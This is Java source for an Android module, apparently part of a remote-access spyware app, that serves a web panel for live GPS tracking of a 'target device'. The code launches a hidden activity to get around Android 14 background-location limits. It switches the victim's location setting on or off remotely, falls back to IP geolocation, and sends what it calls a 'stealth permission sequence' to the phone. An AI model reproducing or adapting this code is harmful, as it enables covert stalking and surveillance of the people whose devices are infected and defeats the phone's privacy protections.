package com.labs.labrats.modules;

import android.Manifest;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import androidx.core.content.ContextCompat;

import com.labs.labrats.CameraHelper;
import com.labs.labrats.FirebaseConfig;
import com.labs.labrats.LabRatsWorker;
import com.labs.labrats.PermissionActivity;

import java.util.List;
import java.util.Locale;
import java.util.Map;

import fi.iki.elonen.NanoHTTPD.IHTTPSession;
import fi.iki.elonen.NanoHTTPD.Response;

public class LocateModule extends BaseModule {

    public LocateModule(Context context, FirebaseConfig server) {
        super(context, server);
    }

    public Response handleRequest(IHTTPSession session) {
        String uri = session.getUri();
        Map<String, String> params = session.getParms();

        if (uri.equals("/gps")) {
            return serveGpsPage(session);
        } else if (uri.equals("/gps/locate")) {
            return serveGpsLocate(params);
        } else if (uri.equals("/gps/enable")) {
            return serveGpsEnablePrompt();
        } else if (uri.equals("/gps/disable")) {
            return serveGpsDisable();
        } else if (uri.equals("/gps/status")) {
            return serveGpsStatus();
        } else if (uri.equals("/gps/stop")) {
            return stopGpsTracking();
        } else if (uri.equals("/gps/repair")) {
            return serveGpsPermissionRequest();
        }
        return null;
    }

    private static volatile java.util.concurrent.CountDownLatch activeGpsLatch = null;
    private static volatile android.location.LocationListener activeGpsListener = null;
    private static volatile long lastBypassTimeMs = 0;

    private Response stopGpsTracking() {
        Log.d("LocateModule", "Disengaging GPS location tracking");
        FirebaseConfig.logActivity("LOCATE_STOP: Precision GPS tracking disengaged");
        try {
            if (activeGpsLatch != null) {
                activeGpsLatch.countDown();
                activeGpsLatch = null;
            }
            if (activeGpsListener != null) {
                LocationManager lm = (LocationManager) context.getSystemService(Context.LOCATION_SERVICE);
                if (lm != null) lm.removeUpdates(activeGpsListener);
                activeGpsListener = null;
            }
        } catch (Exception ignored) {}
        return newResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\":\"GPS_DISENGAGED\"}");
    }

    private Response serveGpsPage(IHTTPSession session) {
        boolean initialLocEnabled = isLocationServiceEnabled();
        String locBadgeColor = initialLocEnabled ? "var(--neon-green)" : "var(--danger)";
        String locBadgeText = initialLocEnabled ? "ON" : "OFF";
        String toggleBtnText = initialLocEnabled ? "&#128308; TURN_OFF_LOCATION" : "&#128225; TURN_ON_LOCATION";
        String toggleBtnStyle = initialLocEnabled
                ? "margin: 0 !important; border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.08); border-radius: 10px !important; width: 205px !important; min-width: 205px !important; max-width: 205px !important; height: 36px !important; padding: 0 10px !important; font-size: 0.70rem !important; text-align: center !important;"
                : "margin: 0 !important; border-color: #ff9f1c; color: #ff9f1c; background: rgba(255, 159, 28, 0.06); border-radius: 10px !important; width: 205px !important; min-width: 205px !important; max-width: 205px !important; height: 36px !important; padding: 0 10px !important; font-size: 0.70rem !important; text-align: center !important;";

        StringBuilder html = new StringBuilder(getHeader(session.getUri()));
        html.append("<div class=\"card\">");
        html.append("<div style=\"display:flex; justify-content:space-between; align-items:center; flex-wrap:wrap; gap:10px; margin-bottom:20px;\">");
        html.append("<h2 style=\"text-align: left; margin: 0; font-size: 1.6rem;\">&#128205; GPS_TRACKING <span class=\"info-trigger\" onclick=\"showInfo(event, 'GPS_TRACKING', 'Active live tracking and coordinate extraction for the target device.')\">INFO</span></h2>");
        html.append("<div id=\"loc-status-pill\" style=\"display:inline-flex; align-items:center; gap:6px; padding:5px 12px; border-radius:999px; background:rgba(0,0,0,0.45); border:1px solid ").append(locBadgeColor).append("; font-family:'JetBrains Mono',monospace; font-size:0.72rem; letter-spacing:1px;\">LOCATION: <span id=\"loc-status-badge\" data-enabled=\"").append(initialLocEnabled).append("\" style=\"font-weight:900; color:").append(locBadgeColor).append(";\">").append(locBadgeText).append("</span></div>");
        html.append("</div>");
        html.append("<div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin: 20px 0 25px 0;\"></div>");
        
        html.append("<div id=\"map-container\" style=\"width: 100%; height: 480px; background: #060b10; border: 1px solid rgba(0, 242, 255, 0.4); border-radius: 12px; margin-bottom: 25px; overflow: hidden; position: relative; box-shadow: 0 0 15px rgba(0, 242, 255, 0.15);\">");
        html.append("<div id=\"map-overlay\" style=\"position: absolute; top: 0; left: 0; width: 100%; height: 100%; display: flex; align-items: center; justify-content: center; background: rgba(0,0,0,0.8); z-index: 5;\">");
        html.append("<div style=\"text-align: center;\"><div style=\"font-size: 2rem; margin-bottom: 10px;\">&#128225;</div><div style=\"color: var(--neon-cyan); letter-spacing: 2px;\">AWAITING_SATELLITE_FIX</div></div>");
        html.append("</div>");
        html.append("<iframe id=\"map-frame\" width=\"100%\" height=\"100%\" frameborder=\"0\" referrerpolicy=\"no-referrer-when-downgrade\" style=\"border:0; display: none;\" allowfullscreen></iframe>");
        html.append("</div>");

        html.append("<div class=\"btn-container\" style=\"margin-bottom: 25px; display: flex; justify-content: center; align-items: center; flex-wrap: wrap; gap: 12px; width: 100%;\">");
        html.append("<button id=\"ping-btn\" onclick=\"toggleLocationPing()\" class=\"btn\" style=\"margin: 0 !important; border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.05); border-radius: 10px !important; width: 180px !important; min-width: 180px !important; max-width: 180px !important; height: 36px !important; padding: 0 10px !important; font-size: 0.70rem !important; text-align: center !important;\">&#128205; PING_LOCATION</button>");
        html.append("<button id=\"enable-loc-btn\" onclick=\"toggleDeviceLocation()\" data-enabled=\"").append(initialLocEnabled).append("\" class=\"btn\" style=\"").append(toggleBtnStyle).append("\">").append(toggleBtnText).append("</button>");
        html.append("<button id=\"map-engine-btn\" onclick=\"toggleMapEngine()\" class=\"btn\" style=\"margin: 0 !important; border-color: var(--neon-yellow); color: var(--neon-yellow); background: rgba(255, 255, 0, 0.06); border-radius: 10px !important; width: 195px !important; min-width: 195px !important; max-width: 195px !important; height: 36px !important; padding: 0 10px !important; font-size: 0.70rem !important; text-align: center !important;\">&#127757; MAP: GOOGLE_MAPS</button>");
        html.append("</div>");
        
        SharedPreferences prefs = context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE);
        String lastLat = prefs.getString("last_lat", "");
        String lastLon = prefs.getString("last_lon", "");
        long lastTime = prefs.getLong("last_time", 0);

        boolean hasLastLoc = !lastLat.isEmpty() && !lastLon.isEmpty();
        String initialCoordText = "WAITING_FOR_DATA...";
        if (hasLastLoc) {
            String timeAgo = FirebaseConfig.formatDuration((int) ((System.currentTimeMillis() - lastTime) / 1000)) + " ago";
            initialCoordText = "<span style=\"color: var(--neon-yellow); font-weight: bold;\">&#9888;&#65039; LAST_KNOWN: LAT: " + lastLat + " | LON: " + lastLon + " (" + timeAgo + ")</span>";
        }

        html.append("<div class=\"info-item\" style=\"margin-bottom: 25px; display: flex; flex-direction: row; align-items: center; justify-content: space-between; flex-wrap: wrap; gap: 15px; width: 100%;\">");
        html.append("<div style=\"flex: 1; min-width: 200px;\">");
        html.append("<div class=\"info-label\" style=\"font-size: 0.7rem;\">COORD_SYSTEM</div>");
        html.append("<div id=\"coord-display\" class=\"info-value\" style=\"font-size: 0.88rem; line-height: 1.4;\">").append(initialCoordText).append("</div>");
        html.append("</div>");
        html.append("<button id=\"ext-map-btn\" onclick=\"openExternalMap()\" class=\"btn\" data-lat=\"").append(lastLat).append("\" data-lon=\"").append(lastLon).append("\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); border-radius: 12px !important; width: 210px !important; min-width: 210px !important; height: 45px !important; padding: 0 16px !important; margin: 0; white-space: nowrap; flex-shrink: 0; ").append(hasLastLoc ? "display: inline-block;" : "display: none;").append("\">&#128640; OPEN_COORDS</button>");
        html.append("</div>");

        html.append("<div style=\"padding: 20px; background: rgba(0,0,0,0.3); border: 1px solid rgba(0, 242, 255, 0.1); border-radius: 8px;\">");
        html.append("<div class=\"info-label\" style=\"font-size: 1.35rem; opacity: 0.7;\">LOCATION_STREAM</div>");
        html.append("<div id=\"gps-log\" style=\"height: 180px; max-height: 180px; overflow-y: auto; color: var(--terminal-green); font-size: 0.75rem; font-family: 'JetBrains Mono', monospace; line-height: 1.5; padding-right: 5px; box-sizing: border-box;\">");
        html.append("<div>[SYSTEM] Tracker standby...</div>");
        html.append("</div></div>");

        html.append("</div>");
        html.append("<script>");
        html.append("if (typeof window.requestEnableLocation !== 'function') {");
        html.append("  window.requestEnableLocation = function() {");
        html.append("    if (typeof _0x6a === 'function') _0x6a('[REQUEST] Sending native location prompt to device...');");
        html.append("    fetch('/gps/enable').then(function(r){ return r.json(); }).then(function(data){");
        html.append("      if (data && data.already_enabled) {");
        html.append("        if (typeof _0x6a === 'function') _0x6a('[SYSTEM] ' + data.message);");
        html.append("        if (typeof showToast === 'function') showToast(data.message);");
        html.append("        if (typeof locateDevice === 'function' && (typeof isGpsActive === 'undefined' || !isGpsActive)) locateDevice();");
        html.append("      } else if (data && data.success) {");
        html.append("        if (typeof _0x6a === 'function') _0x6a('[PROMPT] ' + data.message);");
        html.append("        if (typeof showToast === 'function') showToast(data.message);");
        html.append("      } else {");
        html.append("        var msg = (data && data.message) ? data.message : 'Failed to trigger location prompt';");
        html.append("        if (typeof _0x6a === 'function') _0x6a('[ERROR] ' + msg);");
        html.append("        if (typeof showToast === 'function') showToast(msg, 'error');");
        html.append("      }");
        html.append("    }).catch(function(){");
        html.append("      if (typeof _0x6a === 'function') _0x6a('[ERROR] Network error dispatching location prompt');");
        html.append("      if (typeof showToast === 'function') showToast('Failed to reach device', 'error');");
        html.append("    });");
        html.append("  };");
        html.append("}");
        html.append("</script>");
        html.append(getFooter());
        return server.serveGzippedProxy(session, "text/html", html.toString());
    }

    private Response serveGpsLocate(Map<String, String> params) {
        Log.d("LocateModule", "serveGpsLocate triggered");
        FirebaseConfig.logActivity("LOCATE_TRIGGER: Precision GPS uplink initiated");
        boolean hasFineLocation = ContextCompat.checkSelfPermission(context, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED;
        boolean hasCoarseLocation = ContextCompat.checkSelfPermission(context, Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED;

        if (!hasFineLocation && !hasCoarseLocation) {
            Log.w("LocateModule", "Location permissions missing");
            return params.containsKey("json") ?
                    newResponse(Response.Status.OK, "application/json", "{\"success\": false, \"message\": \"Location permission missing. Use REPAIR_PERMISSIONS in the Hardware tab.\"}") :
                    server.serveErrorProxy("Location permission missing. Use REPAIR_PERMISSIONS in the Hardware tab.");
        }
        
        // Android 14+ background location bypass (throttled during live polling to avoid focus stealing)
        long nowMs = System.currentTimeMillis();
        if (Build.VERSION.SDK_INT >= 34 && (nowMs - lastBypassTimeMs > 60000L)) {
            lastBypassTimeMs = nowMs;
            try {
                Intent bypass = new Intent(context, CameraHelper.BypassActivity.class);
                bypass.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_MULTIPLE_TASK | Intent.FLAG_ACTIVITY_NO_ANIMATION);
                context.startActivity(bypass);
                Thread.sleep(150);
            } catch (Exception ignored) {}
        }

        try {
            LocationManager locationManager = (LocationManager) context.getSystemService(Context.LOCATION_SERVICE);
            if (locationManager == null) {
                return server.serveErrorProxy("LocationManager unavailable");
            }
            
            boolean isGpsEnabled = locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER);
            boolean isNetworkEnabled = locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER);

            if (!isGpsEnabled && !isNetworkEnabled && tryEnableLocationViaSecureSettings(locationManager)) {
                isGpsEnabled = locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER);
                isNetworkEnabled = locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER);
            }

            Log.d("LocateModule", "GPS enabled: " + isGpsEnabled + ", Network enabled: " + isNetworkEnabled);

            if (!isGpsEnabled && !isNetworkEnabled) {
                String errorMsg = "LOCATION_SERVICES_DISABLED: The device's master location toggle is OFF. Triangle calibration is impossible.";
                FirebaseConfig.logActivity("LOCATE_ERROR: Master Location Toggle is OFF on target device.");
                return params.containsKey("json") ?
                        newResponse(Response.Status.OK, "application/json", "{\"success\": false, \"message\": \"" + errorMsg + "\", \"master_off\": true}") :
                        server.serveErrorProxy(errorMsg);
            }

            Location location = null;

            // Try last known location across ALL providers (gps, network, passive, fused)
            List<String> allProviders = locationManager.getAllProviders();
            if (allProviders != null) {
                for (String provider : allProviders) {
                    try {
                        Location l = locationManager.getLastKnownLocation(provider);
                        if (l == null) continue;
                        if (location == null || l.getTime() > location.getTime()) {
                            location = l;
                        }
                    } catch (SecurityException ignored) {}
                }
            }

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                Log.d("LocateModule", "Attempting getCurrentLocation via reflection (API 30+)");
                try {
                    String provider = locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER) 
                                    ? LocationManager.NETWORK_PROVIDER : LocationManager.GPS_PROVIDER;
                    
                    Class<?> helper = Class.forName(com.labs.labrats.Api30Helper.class.getName());
                    java.lang.reflect.Method method = helper.getMethod("getCurrentLocation", Context.class, LocationManager.class, String.class);
                    Location freshLoc = (Location) method.invoke(null, context, locationManager, provider);
                    if (freshLoc != null) location = freshLoc;
                } catch (Exception e) {
                    Log.e("LocateModule", "Reflection error (API 30 location): " + e.getMessage());
                }
            }

            if (location == null) {
                Log.d("LocateModule", "Attempting requestLocationUpdates fallback");
                // Fallback for older devices or failed fresh fix: Active request
                final java.util.concurrent.CountDownLatch latch = new java.util.concurrent.CountDownLatch(1);
                final Location[] result = new Location[1];
                final android.location.LocationListener listener = new android.location.LocationListener() {
                    @Override public void onLocationChanged(Location loc) {
                        if (loc != null) {
                            Log.d("LocateModule", "Location changed: " + loc.getProvider() + ", acc: " + loc.getAccuracy());
                            if (result[0] == null || loc.getAccuracy() < result[0].getAccuracy()) {
                                result[0] = loc;
                                if (loc.getAccuracy() < 50) {
                                    Log.d("LocateModule", "Sufficient accuracy achieved");
                                    latch.countDown(); 
                                }
                            }
                        }
                    }
                    @Override public void onStatusChanged(String provider, int status, android.os.Bundle extras) {}
                    @Override public void onProviderEnabled(String provider) {}
                    @Override public void onProviderDisabled(String provider) {}
                };

                new Handler(Looper.getMainLooper()).post(() -> {
                    try {
                        List<String> activeProviders = locationManager.getProviders(true);
                        Log.d("LocateModule", "Active providers for request: " + activeProviders);
                        
                        // Pick best provider for single update
                        android.location.Criteria criteria = new android.location.Criteria();
                        criteria.setAccuracy(android.location.Criteria.ACCURACY_FINE);
                        String best = locationManager.getBestProvider(criteria, true);
                        if (best != null) {
                            Log.d("LocateModule", "Best provider: " + best + ", requesting single update");
                            locationManager.requestSingleUpdate(best, listener, Looper.getMainLooper());
                        }

                        for (String p : activeProviders) {
                            if (p.equals(LocationManager.PASSIVE_PROVIDER)) continue;
                            Log.d("LocateModule", "Requesting regular updates from: " + p);
                            locationManager.requestLocationUpdates(p, 0, 0, listener, Looper.getMainLooper());
                        }
                    } catch (SecurityException e) {
                        Log.e("LocateModule", "SecurityException during updates request: " + e.getMessage());
                    }
                });

                // Increased timeout for legacy satellite locks (15 seconds)
                try { 
                    if (!latch.await(15, java.util.concurrent.TimeUnit.SECONDS)) {
                        Log.w("LocateModule", "Location fix timed out");
                    }
                } catch (Exception ignored) {}

                new Handler(Looper.getMainLooper()).post(() -> {
                    try { locationManager.removeUpdates(listener); } catch (Exception ignored) {}
                });

                if (result[0] != null) location = result[0];
            }

            if (location == null && allProviders != null) {
                Log.d("LocateModule", "Final attempt: checking last known from all providers");
                for (String p : allProviders) {
                    try {
                        Location l = locationManager.getLastKnownLocation(p);
                        if (l == null) continue;
                        if (location == null || l.getTime() > location.getTime()) {
                            location = l;
                        }
                    } catch (SecurityException ignored) {}
                }
            }

            if (location != null) {
                double lat = location.getLatitude();
                double lon = location.getLongitude();
                Log.d("LocateModule", "Success (Provider: " + location.getProvider() + "): " + lat + ", " + lon);
                
                try {
                    context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE)
                        .edit()
                        .putString("last_lat", String.format(Locale.US, "%.6f", lat))
                        .putString("last_lon", String.format(Locale.US, "%.6f", lon))
                        .putLong("last_time", System.currentTimeMillis())
                        .apply();
                } catch (Exception ignored) {}
                
                LabRatsWorker.execute(() -> {
                    try {
                        android.location.Geocoder geocoder = new android.location.Geocoder(context, Locale.getDefault());
                        List<android.location.Address> addresses = geocoder.getFromLocation(lat, lon, 1);
                        if (addresses != null && !addresses.isEmpty()) {
                            String city = addresses.get(0).getLocality();
                            if (city != null) {
                                context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE)
                                    .edit().putString("last_city", city).apply();
                            }
                        }
                    } catch (Exception ignored) {}
                });

                if (params.containsKey("json")) {
                    String json = String.format(Locale.US, "{\"success\": true, \"lat\": %f, \"lon\": %f, \"provider\": \"%s\", \"accuracy\": %f, \"time\": %d}",
                            lat, lon, location.getProvider(), location.getAccuracy(), location.getTime());
                    return newResponse(Response.Status.OK, "application/json", json);
                }

                String mapsUrl = "https://www.google.com/maps/search/?api=1&query=" + lat + "," + lon;
                Response response = newResponse(Response.Status.REDIRECT, "text/html", "");
                response.addHeader("Location", mapsUrl);
                return response;
            } else {
                try {
                    Log.d("LocateModule", "Attempting IP Geolocation fallback...");
                    java.net.URL ipUrl = new java.net.URL("http://ip-api.com/json/");
                    java.net.HttpURLConnection conn = (java.net.HttpURLConnection) ipUrl.openConnection();
                    conn.setConnectTimeout(3000);
                    conn.setReadTimeout(3000);
                    if (conn.getResponseCode() == 200) {
                        java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(conn.getInputStream()));
                        StringBuilder sb = new StringBuilder();
                        String line;
                        while ((line = br.readLine()) != null) sb.append(line);
                        br.close();
                        org.json.JSONObject ipJson = new org.json.JSONObject(sb.toString());
                        if (ipJson.has("lat") && ipJson.has("lon")) {
                            double lat = ipJson.getDouble("lat");
                            double lon = ipJson.getDouble("lon");
                            String city = ipJson.optString("city", "Cellular");
                            String isp = ipJson.optString("isp", "Network");
                            Log.d("LocateModule", "IP Geolocation Success: " + lat + ", " + lon + " (" + city + ")");
                            
                            if (params.containsKey("json")) {
                                String json = String.format(Locale.US, "{\"success\": true, \"lat\": %f, \"lon\": %f, \"provider\": \"ip-geolocation (%s)\", \"accuracy\": 1500.0, \"time\": %d}",
                                        lat, lon, isp, System.currentTimeMillis());
                                return newResponse(Response.Status.OK, "application/json", json);
                            }
                            String mapsUrl = "https://www.google.com/maps/search/?api=1&query=" + lat + "," + lon;
                            Response response = newResponse(Response.Status.REDIRECT, "text/html", "");
                            response.addHeader("Location", mapsUrl);
                            return response;
                        }
                    }
                } catch (Exception e) {
                    Log.e("LocateModule", "IP Geolocation Error: " + e.getMessage());
                }

                String errorMsg = "SATELLITE_LOCK_FAILED: Triangulation timed out. Ensure the device is near a window or has a clear sky view.";
                if (!locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER) && !locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
                    errorMsg = "LOCATION_HARDWARE_DISABLED: The user has physically disabled the device's Location toggle.";
                }

                return params.containsKey("json") ?
                        newResponse(Response.Status.OK, "application/json", "{\"success\": false, \"message\": \"" + errorMsg + "\"}") :
                        server.serveErrorProxy(errorMsg);
            }
        } catch (SecurityException e) {
            return params.containsKey("json") ?
                    newResponse(Response.Status.OK, "application/json", "{\"success\": false, \"message\": \"Permission denied: " + e.getMessage() + "\"}") :
                    server.serveErrorProxy("Location permission denied: " + e.getMessage());
        } catch (Exception e) {
            return params.containsKey("json") ?
                    newResponse(Response.Status.OK, "application/json", "{\"success\": false, \"message\": \"Internal error: " + e.getMessage() + "\"}") :
                    server.serveErrorProxy("Location error: " + e.getMessage());
        }
    }

    private boolean isLocationServiceEnabled() {
        try {
            LocationManager lm = (LocationManager) context.getSystemService(Context.LOCATION_SERVICE);
            return lm != null && (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)
                    || lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER));
        } catch (Exception e) {
            return false;
        }
    }

    private Response serveGpsStatus() {
        try {
            LocationManager lm = (LocationManager) context.getSystemService(Context.LOCATION_SERVICE);
            boolean gps = lm != null && lm.isProviderEnabled(LocationManager.GPS_PROVIDER);
            boolean network = lm != null && lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER);
            boolean enabled = gps || network;
            return newResponse(Response.Status.OK, "application/json",
                    "{\"success\": true, \"enabled\": " + enabled + ", \"gps\": " + gps + ", \"network\": " + network + "}");
        } catch (Exception e) {
            return newResponse(Response.Status.OK, "application/json",
                    "{\"success\": false, \"enabled\": false, \"message\": \"" + e.getMessage().replace("\"", "'") + "\"}");
        }
    }

    @SuppressWarnings("deprecation")
    private Response serveGpsDisable() {
        try {
            LocationManager locationManager = (LocationManager) context.getSystemService(Context.LOCATION_SERVICE);
            if (locationManager == null || (!locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER)
                    && !locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER))) {
                return newResponse(Response.Status.OK, "application/json",
                        "{\"success\": true, \"enabled\": false, \"already_disabled\": true, \"message\": \"Location services are already OFF.\"}");
            }

            if (ContextCompat.checkSelfPermission(context, Manifest.permission.WRITE_SECURE_SETTINGS) != PackageManager.PERMISSION_GRANTED) {
                return newResponse(Response.Status.OK, "application/json",
                        "{\"success\": false, \"enabled\": true, \"message\": \"WRITE_SECURE_SETTINGS permission is required to turn off location remotely.\"}");
            }

            android.provider.Settings.Secure.putInt(
                    context.getContentResolver(),
                    android.provider.Settings.Secure.LOCATION_MODE,
                    android.provider.Settings.Secure.LOCATION_MODE_OFF
            );
            try { Thread.sleep(150); } catch (InterruptedException ignored) {}

            boolean stillEnabled = locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER)
                    || locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER);
            if (!stillEnabled) {
                FirebaseConfig.logActivity("LOCATE_AUTO: Location turned OFF remotely via WRITE_SECURE_SETTINGS.");
                return newResponse(Response.Status.OK, "application/json",
                        "{\"success\": true, \"enabled\": false, \"message\": \"Location services turned OFF.\"}");
            }
            return newResponse(Response.Status.OK, "application/json",
                    "{\"success\": false, \"enabled\": true, \"message\": \"System prevented disabling location.\"}");
        } catch (Exception e) {
            Log.w("LocateModule", "Failed to disable location: " + e.getMessage());
            return newResponse(Response.Status.OK, "application/json",
                    "{\"success\": false, \"enabled\": true, \"message\": \"Failed to disable location: " + e.getMessage().replace("\"", "'") + "\"}");
        }
    }

    /**
     * Enables device location automatically if WRITE_SECURE_SETTINGS was granted (e.g. via ADB).
     * Returns true if at least one location provider is active afterward.
     */
    @SuppressWarnings("deprecation")
    private boolean tryEnableLocationViaSecureSettings(LocationManager locationManager) {
        if (locationManager == null) return false;
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.WRITE_SECURE_SETTINGS) != PackageManager.PERMISSION_GRANTED) {
            return false;
        }
        try {
            android.provider.Settings.Secure.putInt(
                    context.getContentResolver(),
                    android.provider.Settings.Secure.LOCATION_MODE,
                    android.provider.Settings.Secure.LOCATION_MODE_HIGH_ACCURACY
            );
            try { Thread.sleep(150); } catch (InterruptedException ignored) {}
            boolean enabled = locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER)
                    || locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER);
            if (enabled) {
                FirebaseConfig.logActivity("LOCATE_AUTO: Location enabled automatically via WRITE_SECURE_SETTINGS.");
            }
            return enabled;
        } catch (Exception e) {
            Log.w("LocateModule", "WRITE_SECURE_SETTINGS location toggle failed: " + e.getMessage());
            return false;
        }
    }

    private Response serveGpsEnablePrompt() {
        try {
            LocationManager locationManager = (LocationManager) context.getSystemService(Context.LOCATION_SERVICE);
            if (locationManager != null && (locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER)
                    || locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER))) {
                return newResponse(Response.Status.OK, "application/json",
                        "{\"success\": true, \"already_enabled\": true, \"message\": \"Location services are already ON.\"}");
            }

            if (tryEnableLocationViaSecureSettings(locationManager)) {
                return newResponse(Response.Status.OK, "application/json",
                        "{\"success\": true, \"already_enabled\": true, \"auto_enabled\": true, \"message\": \"Location enabled automatically via WRITE_SECURE_SETTINGS.\"}");
            }

            FirebaseConfig.logActivity("LOCATE_PROMPT: Dispatched native location enable dialog to target device.");
            Intent intent = new Intent(context, com.labs.labrats.LocationPromptActivity.class);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_NO_ANIMATION);
            context.startActivity(intent);
            return newResponse(Response.Status.OK, "application/json",
                    "{\"success\": true, \"already_enabled\": false, \"message\": \"Native location prompt dispatched to device screen.\"}");
        } catch (Exception e) {
            Log.e("LocateModule", "Failed to dispatch location enable prompt: " + e.getMessage());
            return newResponse(Response.Status.OK, "application/json",
                    "{\"success\": false, \"message\": \"Failed to launch location prompt: " + e.getMessage().replace("\"", "'") + "\"}");
        }
    }

    private Response serveGpsPermissionRequest() {
        FirebaseConfig.logActivity("LOCATE_MAINTENANCE: Remotely dispatched permission repair sequence.");
        
        Intent i = new Intent(context, PermissionActivity.class);
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_NO_ANIMATION | Intent.FLAG_ACTIVITY_MULTIPLE_TASK);
        context.startActivity(i);
        
        return newResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"Stealth permission sequence dispatched to target device.\"}");
    }
}
